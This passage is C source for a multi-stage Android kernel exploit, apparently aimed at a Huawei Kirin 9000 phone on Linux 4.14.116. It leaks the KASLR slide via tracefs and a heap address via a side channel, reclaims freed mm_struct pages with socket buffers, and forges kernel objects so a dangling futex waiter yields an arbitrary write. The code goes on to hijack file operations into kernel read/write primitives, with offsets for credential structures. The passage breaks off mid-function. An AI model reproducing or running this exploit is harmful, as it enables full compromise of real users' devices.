/*
 * stage34.c — NOH-AN01 (Kirin 9000, Linux 4.14.116) 阶段 3 + 4
 *
 *   1) KernelSnitch 侧信道泄漏本进程 mm_struct 地址（同阶段 2）
 *   2) 释放 mm_struct slab 页(order-3) → unix socket 的 skb 分片页(order-3)回收
 *      → 页内放伪造对象：fake_lock / fake_w0 / fake_task / fake_fops / SCRATCH
 *   3) futex PI 两次 requeue 造“悬空 waiter”（4.14: struct rt_mutex_waiter = 0x50 字节）
 *   4) pselect6 栈伪造（4.14 几何，全部从镜像反汇编核对）：
 *        SyS_pselect6 帧 0xa0 → core_sys_select 帧 0x1c0，stack_fds = sp+0x50 = S-0x210
 *        do_futex 里悬空 rt_mutex_waiter = S-0x1d0 = stack_fds + 0x40
 *        nfds=320 → 每张位图 0x28 字节：
 *          in      @ S-0x210 (= waiter-0x40)
 *          out     @ S-0x1e8 (= waiter-0x18) → out[3] = waiter+0x00, out[4] = waiter+0x08
 *          ex      @ S-0x1c0 (= waiter+0x10) → ex[0..4] = waiter+0x10..waiter+0x38
 *          res_in  @ S-0x198 (= waiter+0x38) ← do_select 用 in 位图∩fd就绪 算出
 *                  → 正好写成 waiter->lock / prio / deadline（并且会回写到用户缓冲区可自检）
 *   5) sched_setattr(waiter_tid, SCHED_OTHER, nice 0->1)
 *      → __sched_setscheduler → rt_mutex_adjust_pi → rt_mutex_adjust_prio_chain
 *      → rt_mutex_dequeue → rb_erase_cached(&waiter->tree_entry) → 任意写 8 字节
 *   6) 写目标 = payload 页自身的 SCRATCH 槽（不需要 KASLR slide）：
 *      写成功 → 收包读回看到 *SCRATCH == fake_fops（且 fake_fops+8 被写成 target）
 *
 * 环境变量（可选）：
 *   STAGE34_NO_TRIGGER=1     只跑回收 + futex 链 + 栈伪造 + 清理，不触发 sched_setattr（安全自检）
 *   STAGE34_ABSORB_PAGES=N   order-3 吸收上限（默认 8192）
 *   STAGE34_RECLAIM_WANT=N   回收发送次数（默认 24）
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define KERNELSNITCH_IDENTITY_START 0xffffffc000000000ULL
#define KERNELSNITCH_IDENTITY_END   0xffffffffc0000000ULL
#include "ks/kernelsnitch.h"

#ifndef __NR_sched_setattr
#define __NR_sched_setattr 274
#endif

/* ===================== 4.14.116 目标参数 ===================== */
#define MM_SZ_414        0x3c0ULL      /* /proc/slabinfo: mm_struct 960B, 34/slab, order 3 */
#define MM_ORDER_414     3
#define ORDER3_SIZE      (4096UL << MM_ORDER_414)   /* 0x8000 */
#define SKB_SEND_SIZE    (ORDER3_SIZE * 2)          /* 0x10000 */
#define SKB_DATA_DELTA   (-0xe80LL)                 /* payload_base = page_base - 0xe80 */
#define KSNITCH_COLLISIONS 8

/* payload 页内偏移（必须落在 [0xe80, 0x8000) 才会进入 skb 的 order-3 分片页） */
#define FOPS_OFF       0x1000UL
#define LOCK_OFF       0x1350UL
#define W0_OFF         0x2220UL
#define SCRATCH_OFF    0x3000UL
#define FAKE_TASK_OFF  0x3200UL

/* struct task_struct (4.14 反汇编实测) */
#define TS_USAGE_OFF          0x28
#define TS_PRIO_OFF           0x130
#define TS_PI_LOCK_OFF        0xa60
#define TS_PI_WAITERS_OFF     0xa80
#define TS_PI_LEFTMOST_OFF    0xa88
#define TS_PI_TOP_TASK_OFF    0xa90
#define TS_PI_BLOCKED_ON_OFF  0xa98

/* struct rt_mutex (4.14: DEBUG_SPINLOCK → wait_lock 0x18 字节) */
#define RTM_WAIT_LOCK     0x00
#define RTM_WAITERS_NODE  0x18
#define RTM_WAITERS_LEFT  0x20
#define RTM_OWNER         0x28
#define SPINLOCK_MAGIC    0xdead4eadU
#define SPINLOCK_OWNER_INIT 0xffffffffffffffffULL

/* struct rt_mutex_waiter (4.14, size 0x50) */
#define WTR_TREE_PC       0x00
#define WTR_TREE_RIGHT    0x08
#define WTR_TREE_LEFT     0x10
#define WTR_PI_TREE_PC    0x18
#define WTR_TASK          0x30
#define WTR_LOCK          0x38
#define WTR_PRIO          0x40
#define WTR_DEADLINE      0x48

/* 伪造 waiter 的 prio：必须 != task->prio(120→121)，且 > fake_w0->prio(100)。
 * 4 个字节都非 0 才方便在 pselect 位图里让相应 fd 就绪（0x01010182：bits 1,7,8,16,24）。 */
#define STAMP_WAITER_PRIO 0x01010182U
#define FAKE_W0_PRIO      100
#define FAKE_TASK_PRIO_X  120

/* 回收 socket */
#define SKB_RECLAIM_PAIRS 8
#define ORDER3_HOLD_PAIRS_MAX 4000

/* pselect 布局 */
#define PSELECT_NFDS 320
#define PSELECT_WORDS 5

static void LOG(const char *fmt, ...);

/* ===================== 阶段 1：tracefs raw 记录泄漏 KASLR slide ===================== */
#define SLIDE_LINK_BASE  0xffffff8008080000ULL
#define SLIDE_IMAGE_ETEXT 0x1e10000ULL
#define SLIDE_LIMIT      (128ULL << 30)
#define SLIDE_ALIGN      (2ULL << 20)
#define TRACEFS          "/sys/kernel/debug/tracing"

/* 相对 _text 的偏移（4.14.116，见 target_pack.h） */
#define OFF_ASHMEM_MISC_FOPS    0x02e65978ULL  /* &ashmem_misc.fops (= ashmem_misc+0x10) */
#define OFF_ASHMEM_FOPS         0x01f4ad68ULL
#define OFF_CONFIGFS_READ_FILE  0x01ddd384ULL  /* thunk */
#define OFF_CONFIGFS_WRITE_BIN  0x01dde4e8ULL  /* thunk */
#define OFF_ASHMEM_IOCTL        0x01dd20f4ULL  /* thunk */
#define OFF_ASHMEM_MMAP         0x01dd2334ULL  /* thunk */
#define OFF_ASHMEM_OPEN         0x01ddee48ULL  /* thunk */
#define OFF_ASHMEM_RELEASE      0x01ddee4cULL  /* thunk */
#define OFF_LINUX_BANNER        0x01e216b1ULL
#define OFF_INIT_TASK           0x02d2b580ULL
#define OFF_INIT_CRED           0x02d3cd48ULL
#define OFF_PER_CPU_OFFSET      0x02d1a690ULL
#define OFF_ENTRY_TASK          0x02992070ULL
#define OFF_TASK_REAL_CRED      0x970
#define OFF_TASK_CRED           0x978
#define OFF_HKIP_UID_BITS       0x03186000ULL
#define OFF_HKIP_GID_BITS       0x03187000ULL

static uint64_t g_slide, g_text;

struct s_gp {
  char name[80];
  unsigned long long key;
  unsigned long off;
  int pid;
  unsigned long long delay;
  int used;
};
struct s_rr { int pid; unsigned long long caller; unsigned long long delay; };

static const struct { const char *name; unsigned long off; } slide_known[] = {
  {"worker_thread", 0x11e89c},
  {"rcu_gp_kthread", 0x1df024},
  {"wait_on_page_bit", 0x2e7bf0},
  {"SyS_mprotect", 0x364430},
  {"SyS_madvise", 0x3722e0},
  {"blk_execute_rq", 0x7b4f94},
  {"kbase_instr_hwcnt_wait_for_dump", 0xb41d2c},
  {"kbase_pm_protected_mode_disable", 0xb491c4},
  {"pm_schedule_suspend", 0xb6ee5c},
  {"rpm_resume", 0xb704d0},
  {"i2c_dw_xfer", 0xbdd858},
  {"binder_alloc_new_buf", 0x11066e8},
  {"hisi_adc_send_wait", 0x11f0fb0},
  {"hisi_mbox_task_send_sync", 0x11f1e78},
  {"hrtimer_nanosleep", 0x1f07cc},
  {"SyS_nanosleep", 0x1f08d8},
  {"pipe_read", 0x3d3194},
};
#define SLIDE_NKNOW ((int)(sizeof(slide_known) / sizeof(slide_known[0])))

static int tr_write(const char *path, const char *s) {
  int fd = open(path, O_WRONLY | O_CLOEXEC);
  if (fd < 0) return -1;
  ssize_t r = write(fd, s, strlen(s));
  close(fd);
  return r < 0 ? -1 : 0;
}

static char *tr_slurp(const char *path, size_t *out_len) {
  int fd = open(path, O_RDONLY | O_CLOEXEC | O_NONBLOCK);
  if (fd < 0) return NULL;
  size_t cap = 1 << 16, len = 0;
  char *buf = malloc(cap);
  if (!buf) { close(fd); return NULL; }
  for (;;) {
    if (len + 4096 > cap) {
      if (cap > (8u << 20)) break;
      cap *= 2;
      char *nb = realloc(buf, cap);
      if (!nb) break;
      buf = nb;
    }
    ssize_t n = read(fd, buf + len, cap - len - 1);
    if (n <= 0) break;
    len += (size_t)n;
  }
  close(fd);
  buf[len] = 0;
  if (out_len) *out_len = len;
  return buf;
}

static int slide_parse_text(char *text, struct s_gp *gp, int maxgp) {
  int n = 0;
  char *save = NULL;
  for (char *line = strtok_r(text, "\n", &save); line; line = strtok_r(NULL, "\n", &save)) {
    char *p = strstr(line, "sched_blocked_reason: pid=");
    if (!p) continue;
    int pid = 0, iowait = 0;
    char name[80] = {0};
    unsigned long off = 0, size = 0;
    unsigned long long delay = 0;
    if (sscanf(p, "sched_blocked_reason: pid=%d iowait=%d caller=%79[^+]+0x%lx/%lx delay=%llu",
               &pid, &iowait, name, &off, &size, &delay) != 6)
      continue;
    if (n >= maxgp) break;
    memset(&gp[n], 0, sizeof(gp[n]));
    gp[n].pid = pid; gp[n].off = off; gp[n].delay = delay;
    snprintf(gp[n].name, sizeof(gp[n].name), "%s", name);
    n++;
  }
  return n;
}

static int leak_slide(uint64_t *out_slide) {
  static struct s_gp gp[2048];
  static struct s_rr rr[4096];
  for (int round = 0; round < 4; round++) {
    tr_write(TRACEFS "/tracing_on", "0\n");
    tr_write(TRACEFS "/trace", "\n");
    if (tr_write(TRACEFS "/events/sched/sched_blocked_reason/enable", "1\n") < 0) {
      LOG("[-] slide: cannot enable sched_blocked_reason errno=%d", errno);
      return 0;
    }
    tr_write(TRACEFS "/tracing_on", "1\n");
    usleep(400 * 1000);
    tr_write(TRACEFS "/tracing_on", "0\n");
    tr_write(TRACEFS "/events/sched/sched_blocked_reason/enable", "0\n");

    size_t tlen = 0;
    char *text = tr_slurp(TRACEFS "/trace", &tlen);
    int ngp = text ? slide_parse_text(text, gp, 2048) : 0;
    free(text);

    int nrr = 0;
    for (int c = 0; c < 16; c++) {
      char path[256];
      snprintf(path, sizeof(path), TRACEFS "/per_cpu/cpu%d/trace_pipe_raw", c);
      size_t len = 0;
      char *buf = tr_slurp(path, &len);
      if (!buf) continue;
      size_t i = 0;
      while (i + 44 <= len && nrr < 4096) {
        unsigned short t = (unsigned char)buf[i] | ((unsigned char)buf[i + 1] << 8);
        if (t == 51 && (unsigned char)buf[i + 2] < 0x40) {
          int pid; unsigned long long caller, delay;
          memcpy(&pid, buf + i + 8, 4);
          memcpy(&caller, buf + i + 16, 8);
          memcpy(&delay, buf + i + 32, 8);
          if (caller >= 0xffffff8000000000ULL && pid > 0 && pid < (1 << 22)) {
            rr[nrr].pid = pid; rr[nrr].caller = caller; rr[nrr].delay = delay;
            nrr++;
            i += 44;
            continue;
          }
        }
        i++;
      }
      free(buf);
    }
    LOG("[*] slide round %d: text=%d raw=%d", round, ngp, nrr);
    if (ngp < 1 || nrr < 1) continue;

    int matched = 0;
    for (int i = 0; i < ngp; i++) {
      for (int j = 0; j < nrr; j++) {
        if (rr[j].pid == gp[i].pid && (rr[j].delay >> 10) == gp[i].delay) {
          gp[i].key = rr[j].caller - gp[i].off;
          matched++;
          rr[j].pid = -1;
          break;
        }
      }
    }
    int good = 0;
    for (int i = 0; i < ngp; i++) {
      if (!gp[i].key) continue;
      int ok = 1;
      for (int j = i + 1; j < ngp; j++)
        if (gp[j].key && strcmp(gp[j].name, gp[i].name) == 0 && gp[j].key != gp[i].key) { ok = 0; break; }
      if (ok) { gp[i].used = 1; good++; }
    }
    unsigned long long best_slide = 0; long long best_val = -1;
    int best_score = 0, best_kok = 0, best_kbad = 0;
    for (unsigned long long sl = 0; sl < SLIDE_LIMIT; sl += SLIDE_ALIGN) {
      int score = 0, kok = 0, kbad = 0;
      for (int i = 0; i < ngp; i++) {
        if (!gp[i].used) continue;
        unsigned long long sym = gp[i].key - SLIDE_LINK_BASE - sl;
        if (!(sym >= 0x1000 && sym < SLIDE_IMAGE_ETEXT && (sym & 3) == 0)) continue;
        score++;
        for (int k = 0; k < SLIDE_NKNOW; k++) {
          if (strcmp(slide_known[k].name, gp[i].name) == 0) {
            if (slide_known[k].off == sym) kok++; else kbad++;
            break;
          }
        }
      }
      long long val = -(long long)kbad * 100000000LL + (long long)kok * 100000LL + score;
      if (val > best_val) { best_val = val; best_slide = sl; best_score = score; best_kok = kok; best_kbad = kbad; }
    }
    LOG("[*] slide: matched=%d valid=%d cand=%llx score=%d kok=%d kbad=%d",
        matched, good, best_slide, best_score, best_kok, best_kbad);
    if (best_kok >= 1 && best_kbad == 0 && best_score >= 3) {
      *out_slide = best_slide;
      return 1;
    }
    tr_write(TRACEFS "/trace", "\n");
  }
  return 0;
}

/* ===================== 阶段 5：fake fops 劫持 + configfs kRead/kWrite ===================== */
static int g_rwfd = -1;
static volatile int g_milestone;

#define ASH_PREFIX_LEN 11
#define CFG_PAGE_OFF        0x10
#define CFG_MUTEX_OFF       0x20
#define CFG_NEEDS_FILL_OFF  0x60
#define CFG_WRITE_FLAG_OFF  0x64
#define CFG_READ_FLAG_OFF   0x65
#define CFG_BIN_BUFFER_OFF  0x68
#define CFG_BIN_SIZE_OFF    0x70
#define CFG_CB_MAX_OFF      0x74
#define CFG_BIN_WINDOW      0x02020202U
#define ASHMEM_SET_NAME     0x41007701UL

static void cfg_put64(unsigned char *b, size_t asma_off, uint64_t v) {
  memcpy(b + asma_off - ASH_PREFIX_LEN, &v, 8);
}
static void cfg_put32(unsigned char *b, size_t asma_off, uint32_t v) {
  memcpy(b + asma_off - ASH_PREFIX_LEN, &v, 4);
}

static int cfg_init_blob(unsigned char *blob) {
  memset(blob, 1, 128);
  memset(blob + (CFG_MUTEX_OFF - ASH_PREFIX_LEN), 0, CFG_NEEDS_FILL_OFF - CFG_MUTEX_OFF);
  return 0;
}

/* SET_NAME 按 C 字符串拷贝（遇 0 截断）；先整段用 1 填零位，再从高到低逐位补 0 */
static int cfg_set_name_blob(int fd, const unsigned char *blob, size_t len) {
  unsigned char name[256];
  for (size_t i = 0; i < len; i++) name[i] = blob[i] ? blob[i] : 1;
  name[len] = 0;
  if (ioctl(fd, ASHMEM_SET_NAME, name) != 0) return -1;
  for (size_t i = len; i > 0; i--) {
    if (blob[i - 1] != 0) continue;
    for (size_t j = 0; j + 1 < i; j++) name[j] = blob[j] ? blob[j] : 1;
    name[i - 1] = 0;
    if (ioctl(fd, ASHMEM_SET_NAME, name) != 0) return -1;
  }
  return 0;
}

static int cfg_window(uintptr_t target, uintptr_t *base, off_t *pos) {
  uintptr_t selected = target & ~(uintptr_t)0xffffffUL;
  if (((selected >> 24) & 0xff) == 0) {
    if (selected < 0x1000000UL) return -1;
    selected -= 0x1000000UL;
  }
  if (!selected) return -1;
  if (target < selected || target - selected >= (uintptr_t)CFG_BIN_WINDOW) return -1;
  *base = selected;
  *pos = (off_t)(target - selected);
  return 0;
}

static ssize_t noh_kread(int fd, uintptr_t target, void *data, size_t len) {
  unsigned char blob[128];
  uintptr_t base; off_t pos;
  if (cfg_window(target, &base, &pos)) { errno = E2BIG; return -1; }
  if ((uint64_t)pos + len > CFG_BIN_WINDOW) { errno = E2BIG; return -1; }
  cfg_init_blob(blob);
  cfg_put64(blob, CFG_PAGE_OFF, base);
  cfg_put32(blob, CFG_NEEDS_FILL_OFF, 0);
  if (cfg_set_name_blob(fd, blob, sizeof(blob)) != 0) return -1;
  return pread(fd, data, len, pos);
}

static ssize_t noh_kwrite(int fd, uintptr_t target, const void *data, size_t len) {
  unsigned char blob[128];
  uintptr_t base; off_t pos;
  if (cfg_window(target, &base, &pos)) { errno = E2BIG; return -1; }
  if ((uint64_t)pos + len > CFG_BIN_WINDOW) { errno = E2BIG; return -1; }
  cfg_init_blob(blob);
  blob[CFG_WRITE_FLAG_OFF - ASH_PREFIX_LEN] = 0;
  blob[CFG_READ_FLAG_OFF - ASH_PREFIX_LEN] = 0;
  cfg_put64(blob, CFG_BIN_BUFFER_OFF, base);
  cfg_put32(blob, CFG_BIN_SIZE_OFF, CFG_BIN_WINDOW);
  cfg_put32(blob, CFG_CB_MAX_OFF, 0);
  if (cfg_set_name_blob(fd, blob, sizeof(blob)) != 0) return -1;
  return pwrite(fd, data, len, pos);
}



/* ===================== 日志（裸 fd，便于挪到高位避免被 dup2 覆盖） ===================== */
static int g_logfd = -1;

static long long now_ms(void) {
  struct timespec ts;
  clock_gettime(CLOCK_MONOTONIC, &ts);
  return (long long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}
static long long g_t0_ms;

static void LOG(const char *fmt, ...) {
  char buf[1024], out[1200];
  va_list ap;
  long long el;
  int n;
  va_start(ap, fmt);
  vsnprintf(buf, sizeof(buf), fmt, ap);
  va_end(ap);
  el = now_ms() - g_t0_ms;
  n = snprintf(out, sizeof(out), "[%6lld.%03lld] %s\n", el / 1000, el % 1000, buf);
  if (n > 0) {
    ssize_t w = write(1, out, (size_t)n);
    (void)w;
    if (g_logfd >= 0) {
      w = write(g_logfd, out, (size_t)n);
      fsync(g_logfd);
    }
  }
}

static void log_mm_slabinfo(const char *stage) {
  if (!getenv("STAGE34_SLUB_DIAG")) return;
  int fd = open("/proc/slabinfo", O_RDONLY | O_CLOEXEC);
  if (fd < 0) { LOG("[-] slabinfo %s: open errno=%d", stage, errno); return; }
  static char buf[65536];
  ssize_t n = 0;
  for (;;) {
    ssize_t r = read(fd, buf + n, sizeof(buf) - 1 - (size_t)n);
    if (r <= 0) break;
    n += r;
    if ((size_t)n >= sizeof(buf) - 1) break;
  }
  close(fd);
  if (n <= 0) { LOG("[-] slabinfo %s: read errno=%d", stage, errno); return; }
  buf[n] = 0;
  char *line = strstr(buf, "mm_struct ");
  if (line) {
    char *e = strchr(line, '\n');
    if (e) *e = 0;
    LOG("[*] slabinfo %s: %s", stage, line);
  } else {
    LOG("[-] slabinfo %s: no mm_struct line", stage);
  }
}

static void put64(unsigned char *p, size_t off, uint64_t v) { memcpy(p + off, &v, 8); }
static void put32(unsigned char *p, size_t off, uint32_t v) { memcpy(p + off, &v, 4); }

/* ===================== 泄漏出来的地址 / payload 地址 ===================== */
static uintptr_t page_base;
static uintptr_t payload_base;
static uintptr_t fake_fops;
static uintptr_t fake_lock;
static uintptr_t fake_w0;
static uintptr_t fake_task;
static uintptr_t binwrite_target;

static unsigned char *skb_buf;

/* ===================== 子进程/memfd 工具 ===================== */
static _Atomic int g_clone_fail, g_clone_ok;

static pid_t clone_child(void) {
  pid_t child = (pid_t)syscall(SYS_clone, (unsigned long)SIGCHLD, 0, 0, 0, 0);
  if (child < 0) { atomic_fetch_add(&g_clone_fail, 1); if (atomic_load(&g_clone_fail) <= 3) LOG("[-] clone failed errno=%d", errno); }
  else atomic_fetch_add(&g_clone_ok, 1);
  if (child == 0) {
    prctl(PR_SET_PDEATHSIG, SIGKILL);
    if (getppid() == 1) _exit(0);
    pin_to_core(0);
    for (;;) pause();
  }
  return child;
}

static pid_t clone_leak_child(struct kernelsnitch_shared_state *ks) {
  pid_t child = (pid_t)syscall(SYS_clone, (unsigned long)SIGCHLD, 0, 0, 0, 0);
  if (child == 0) {
    kernelsnitch_find_collisions(ks);
    _exit(0);
  }
  return child;
}

static int open_memfd(pid_t child) {
  char path[64];
  snprintf(path, sizeof(path), "/proc/%d/mem", child);
  return open(path, O_RDONLY | O_CLOEXEC);
}

static void kill_child(pid_t child) {
  if (child <= 0) return;
  kill(child, SIGKILL);
  waitpid(child, NULL, 0);
}

struct mm_ctx {
  size_t mm_cnt;
  pid_t *childs;
  int *memfds;
};

static struct mm_ctx prepare_ctx, spray_ctx, pre_ctx, post_ctx;
static pid_t child_leak;
static int memfd_leak = -1;
static size_t mm_objs_per_slab;

/* ===================== 回收 socket ===================== */
static int reclaim_sv[SKB_RECLAIM_PAIRS][2];
static int order3_hold_sv[ORDER3_HOLD_PAIRS_MAX][2];
static int order3_hold_pairs;
static int order3_hold_inited;

static void order3_hold_end(void) {
  if (!order3_hold_inited) return;
  for (int p = 0; p < order3_hold_pairs; p++) {
    for (int i = 0; i < 2; i++) {
      if (order3_hold_sv[p][i] >= 0) {
        close(order3_hold_sv[p][i]);
        order3_hold_sv[p][i] = -1;
      }
    }
  }
  order3_hold_pairs = 0;
}

static long env_long(const char *name, long defv) {
  const char *e = getenv(name);
  if (!e || !*e) return defv;
  return strtol(e, NULL, 0);
}

static void order3_hold_begin(const struct msghdr *msg) {
  long max_pages = env_long("STAGE34_ABSORB_PAGES", 8192);
  long pages = 0;
  int skbs = 0;
  if (!order3_hold_inited) {
    for (int p = 0; p < ORDER3_HOLD_PAIRS_MAX; p++) {
      order3_hold_sv[p][0] = -1;
      order3_hold_sv[p][1] = -1;
    }
    order3_hold_inited = 1;
  }
  while (order3_hold_pairs < ORDER3_HOLD_PAIRS_MAX && pages < max_pages) {
    int p = order3_hold_pairs;
    if (socketpair(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0, order3_hold_sv[p]) != 0)
      break;
    order3_hold_pairs++;
    int sent = 0;
    for (int i = 0; i < 3; i++) {
      if (sendmsg(order3_hold_sv[p][0], msg, MSG_DONTWAIT) <= 0) break;
      sent++;
    }
    if (!sent) {
      close(order3_hold_sv[p][0]);
      close(order3_hold_sv[p][1]);
      order3_hold_sv[p][0] = -1;
      order3_hold_sv[p][1] = -1;
      order3_hold_pairs--;
      break;
    }
    skbs += sent;
    pages += (long)sent * 2;
  }
  LOG("[*] order3 absorb: pairs=%d skbs=%d pages=%ld", order3_hold_pairs, skbs, pages);
}

/* ---- payload 页里的常值哨兵 ---- */
#define CANARY_PARENT_L 0x4545454545454545ULL  /* fake_fops+0x10: 被读来比较，不能等于栈地址 */
#define CANARY_PARENT_PC 0x4343434343434343ULL
#define CANARY_PARENT_R 0x4444444444444444ULL  /* fake_fops+0x08: 写完后变成 target */
#define CANARY_SCRATCH  0x5351525351525351ULL

static void build_payload(uintptr_t base) {
  payload_base = base + (uintptr_t)SKB_DATA_DELTA;
  fake_fops = payload_base + FOPS_OFF;
  fake_lock = payload_base + LOCK_OFF;
  fake_w0 = payload_base + W0_OFF;
  fake_task = payload_base + FAKE_TASK_OFF;
  binwrite_target = g_text + OFF_ASHMEM_MISC_FOPS;

  memset(skb_buf, 0, SKB_SEND_SIZE);
  for (size_t chunk = 0; chunk < SKB_SEND_SIZE; chunk += ORDER3_SIZE) {
    unsigned char *p = skb_buf + chunk;

    /* ---- fake rt_mutex ---- */
    put32(p, LOCK_OFF + 0x00, 0);                     /* raw_lock = unlocked */
    put32(p, LOCK_OFF + 0x04, SPINLOCK_MAGIC);
    put32(p, LOCK_OFF + 0x08, 0xffffffffU);           /* owner_cpu = -1 */
    put32(p, LOCK_OFF + 0x0c, 0);
    put64(p, LOCK_OFF + 0x10, SPINLOCK_OWNER_INIT);   /* spinlock owner = -1 */
    put64(p, LOCK_OFF + RTM_WAITERS_NODE, fake_w0);
    put64(p, LOCK_OFF + RTM_WAITERS_LEFT, fake_w0);
    put64(p, LOCK_OFF + RTM_OWNER, fake_task | 1);

    /* ---- fake_w0: lock 的 top waiter ---- */
    put64(p, W0_OFF + WTR_TREE_PC, 1);                /* 黑根 */
    put64(p, W0_OFF + WTR_TREE_RIGHT, 0);
    put64(p, W0_OFF + WTR_TREE_LEFT, 0);
    put64(p, W0_OFF + WTR_PI_TREE_PC, 0);
    put64(p, W0_OFF + 0x20, 0);
    put64(p, W0_OFF + 0x28, 0);
    put64(p, W0_OFF + WTR_TASK, fake_task);
    put64(p, W0_OFF + WTR_LOCK, fake_lock);           /* BUG_ON(top_waiter->lock != lock) 用 */
    put32(p, W0_OFF + WTR_PRIO, FAKE_W0_PRIO);
    put32(p, W0_OFF + WTR_PRIO + 4, 0);
    put64(p, W0_OFF + WTR_DEADLINE, 0);

    /* ---- fake task_struct ---- */
    put32(p, FAKE_TASK_OFF + TS_USAGE_OFF, 0x100);
    put32(p, FAKE_TASK_OFF + TS_PRIO_OFF, FAKE_TASK_PRIO_X);
    put32(p, FAKE_TASK_OFF + TS_PI_LOCK_OFF + 0x00, 0);
    put32(p, FAKE_TASK_OFF + TS_PI_LOCK_OFF + 0x04, SPINLOCK_MAGIC);
    put32(p, FAKE_TASK_OFF + TS_PI_LOCK_OFF + 0x08, 0xffffffffU);
    put32(p, FAKE_TASK_OFF + TS_PI_LOCK_OFF + 0x0c, 0);
    put64(p, FAKE_TASK_OFF + TS_PI_LOCK_OFF + 0x10, SPINLOCK_OWNER_INIT);
    put64(p, FAKE_TASK_OFF + TS_PI_WAITERS_OFF, 0);
    put64(p, FAKE_TASK_OFF + TS_PI_LEFTMOST_OFF, 0);
    put64(p, FAKE_TASK_OFF + TS_PI_TOP_TASK_OFF, 0);
    put64(p, FAKE_TASK_OFF + TS_PI_BLOCKED_ON_OFF, 0);

    /* ---- fake_fops：既是 rb_erase 的 parent 节点，也是真 file_operations ---- */
    put64(p, FOPS_OFF + 0x00, 0);                                        /* owner */
    put64(p, FOPS_OFF + 0x08, 0);                                        /* llseek（随后被 rb_erase 改写成 target） */
    put64(p, FOPS_OFF + 0x10, g_text + OFF_CONFIGFS_READ_FILE);          /* read */
    put64(p, FOPS_OFF + 0x18, g_text + OFF_CONFIGFS_WRITE_BIN);          /* write */
    put64(p, FOPS_OFF + 0x48, g_text + OFF_ASHMEM_IOCTL);                /* unlocked_ioctl */
    put64(p, FOPS_OFF + 0x58, g_text + OFF_ASHMEM_MMAP);                 /* mmap */
    /* 4.14 file_operations 没有 mmap_supported_flags：open=0x60, flush=0x68, release=0x70
     * （已由 misc_open 0xad5850 [f_op+0x60]、____fput 0x3c4d78 [f_op+0x70]、filp_close [f_op+0x68] 反汇编核对） */
    put64(p, FOPS_OFF + 0x60, g_text + OFF_ASHMEM_OPEN);                 /* open */
    put64(p, FOPS_OFF + 0x70, g_text + OFF_ASHMEM_RELEASE);              /* release */

    /* ---- 写目标槽 ---- */
    put64(p, SCRATCH_OFF, CANARY_SCRATCH);
  }
}

/* ===================== 页回收（mm_struct slab → skb 分片页） ===================== */
static int prepare_kernel_page(void) {
  mm_objs_per_slab = ORDER3_SIZE / MM_SZ_414; /* 34 */
  LOG("[*] prepare_kernel_page: mm_objs_per_slab=%zu", mm_objs_per_slab);

  prepare_ctx.mm_cnt = 32 * mm_objs_per_slab;
  prepare_ctx.childs = calloc(prepare_ctx.mm_cnt, sizeof(pid_t));
  prepare_ctx.memfds = calloc(prepare_ctx.mm_cnt, sizeof(int));

  spray_ctx.mm_cnt = (1 + 5) * mm_objs_per_slab;
  spray_ctx.childs = calloc(spray_ctx.mm_cnt, sizeof(pid_t));
  spray_ctx.memfds = calloc(spray_ctx.mm_cnt, sizeof(int));

  pre_ctx.mm_cnt = mm_objs_per_slab - 1;
  pre_ctx.childs = calloc(pre_ctx.mm_cnt, sizeof(pid_t));
  pre_ctx.memfds = calloc(pre_ctx.mm_cnt, sizeof(int));

  post_ctx.mm_cnt = mm_objs_per_slab;
  post_ctx.childs = calloc(post_ctx.mm_cnt, sizeof(pid_t));
  post_ctx.memfds = calloc(post_ctx.mm_cnt, sizeof(int));

  pin_to_core(0);
  for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) prepare_ctx.childs[i] = clone_child();
  /* 立即打开 /proc/<pid>/mem 把 mm_struct 钉住（否则 kill 子进程时 mm 就被释放了） */
  for (size_t i = 0; i < prepare_ctx.mm_cnt; i++)
    prepare_ctx.memfds[i] = open_memfd(prepare_ctx.childs[i]);
  for (size_t i = 0; i < spray_ctx.mm_cnt; i++) {
    spray_ctx.childs[i] = clone_child();
    spray_ctx.memfds[i] = open_memfd(spray_ctx.childs[i]);
  }
  LOG("[*] cloned prepare=%zu spray=%zu (memfds pinned)", prepare_ctx.mm_cnt, spray_ctx.mm_cnt);

  int ncpu = (int)sysconf(_SC_NPROCESSORS_ONLN);
  struct kernelsnitch_shared_state *ks =
      kernelsnitch_setup(MM_SZ_414, MM_ORDER_414, ncpu, KSNITCH_COLLISIONS, 0, 0);

  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) pre_ctx.childs[i] = clone_child();
  child_leak = clone_leak_child(ks);
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) post_ctx.childs[i] = clone_child();
  LOG("[*] cloned pre=%zu leak=%d post=%zu (clone ok=%d fail=%d)", pre_ctx.mm_cnt, (int)child_leak, post_ctx.mm_cnt, atomic_load(&g_clone_ok), atomic_load(&g_clone_fail));

  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) pre_ctx.memfds[i] = open_memfd(pre_ctx.childs[i]);
  memfd_leak = open_memfd(child_leak);
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) post_ctx.memfds[i] = open_memfd(post_ctx.childs[i]);
  if (memfd_leak < 0) { LOG("[-] open /proc/%d/mem failed errno=%d", (int)child_leak, errno); return 0; }
  {
    int bad = 0;
    for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) if (prepare_ctx.memfds[i] < 0) bad++;
    LOG("[*] memfd check prepare: bad=%d", bad);
    bad = 0;
    for (size_t i = 0; i < spray_ctx.mm_cnt; i++) if (spray_ctx.memfds[i] < 0) bad++;
    LOG("[*] memfd check spray: bad=%d", bad);
    bad = 0;
    for (size_t i = 0; i < pre_ctx.mm_cnt; i++) if (pre_ctx.memfds[i] < 0) bad++;
    LOG("[*] memfd check pre: bad=%d", bad);
    bad = 0;
    for (size_t i = 0; i < post_ctx.mm_cnt; i++) if (post_ctx.memfds[i] < 0) bad++;
    LOG("[*] memfd check post: bad=%d", bad);
  }

